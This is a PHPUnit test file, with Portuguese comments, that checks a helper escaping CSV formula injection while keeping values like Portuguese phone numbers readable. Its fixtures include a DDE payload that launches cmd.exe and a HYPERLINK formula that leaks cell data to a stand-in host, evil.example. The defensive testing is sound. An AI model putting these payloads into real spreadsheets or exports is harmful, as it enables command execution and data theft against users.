<?php

namespace Tests\Unit;

use App\Support\CsvValue;
use PHPUnit\Framework\TestCase;

/**
 * CSV / Formula Injection (CWE-1236) — ver o docblock do App\Support\CsvValue.
 *
 * O que estes testes fixam é o compromisso difícil do escape: neutralizar o
 * que o Excel executaria SEM estragar o que a equipa precisa de ler. Um
 * telefone português (`+351912345678`) é, literalmente, uma célula "perigosa";
 * a plica tem de continuar a deixá-lo legível.
 */
class CsvValueTest extends TestCase
{
    /**
     * Cada prefixo que faz uma folha de cálculo avaliar a célula.
     *
     * @return array<string, array{0: string}>
     */
    public static function dangerousValues(): array
    {
        return [
            // O payload real do relatório: DDE para o cmd.exe.
            'DDE cmd' => ["=cmd|' /C calc'!A1"],
            'formula' => ['=1+1'],
            'hyperlink exfiltration' => ['=HYPERLINK("http://evil.example/?d="&A1,"clique")'],
            'plus' => ['+1+1'],
            'minus' => ['-1+1'],
            'minus then cell ref' => ['-A1'],
            'minus number then text' => ['-5000,00 ;=1+1'],
            'at sign' => ['@SUM(A1:A9)'],
            'tab' => ["\t=1+1"],
            'carriage return' => ["\r=1+1"],
            // O telefone: valor LEGÍTIMO, prefixo perigoso.
            'portuguese phone' => ['+351912345678'],
        ];
    }

    /** @dataProvider dangerousValues */
    public function test_a_formula_leading_value_is_neutralised(string $value): void
    {
        $safe = CsvValue::safe($value);

        $this->assertSame("'" . $value, $safe);
        // A plica é o ÚNICO acrescento: o valor não é truncado nem reescrito.
        $this->assertSame($value, substr($safe, 1));
    }

    /**
     * O ponto do escape: o telefone continua a ler-se. A plica é um marcador
     * de texto do Excel — não aparece na célula — e o número fica intacto.
     */
    public function test_a_legitimate_phone_stays_readable(): void
    {
        $this->assertSame("'+351912345678", CsvValue::safe('+351912345678'));
        $this->assertSame('+351912345678', ltrim(CsvValue::safe('+351912345678'), "'"));
    }

    /**
     * @return array<string, array{0: mixed, 1: string|null}>
     */
    public static function harmlessValues(): array
    {
        return [
            'name' => ['Maria Exemplo', 'Maria Exemplo'],
            'email' => ['maria@example.com', 'maria@example.com'],
            'local phone' => ['912345678', '912345678'],
            'accents' => ['João Conceição', 'João Conceição'],
            'pt decimal' => ['180000,00', '180000,00'],
            'integer' => [30, '30'],
            'float' => [180000.5, '180000.5'],
            'empty string' => ['', ''],
            'null stays null' => [null, null],
            // Um número negativo puro não é fórmula (LF-100244): sem plica,
            // continua a ser um número na folha de cálculo.
            'negative pt decimal' => ['-5000,00', '-5000,00'],
            'negative percentage' => ['-2,13', '-2,13'],
            'negative dot decimal' => ['-2.13', '-2.13'],
            'negative float' => [-5000.5, '-5000.5'],
            // Um `=` no MEIO não é fórmula nenhuma.
            'equals inside' => ['a=b', 'a=b'],
        ];
    }

    /** @dataProvider harmlessValues */
    public function test_a_harmless_value_is_untouched(mixed $value, ?string $expected): void
    {
        $this->assertSame($expected, CsvValue::safe($value));
    }

    public function test_the_row_helper_covers_every_column_and_keeps_the_order(): void
    {
        $this->assertSame(
            ['1', "'=1+1", 'Maria', "'+351912345678", null],
            CsvValue::row([1, '=1+1', 'Maria', '+351912345678', null])
        );
    }
}
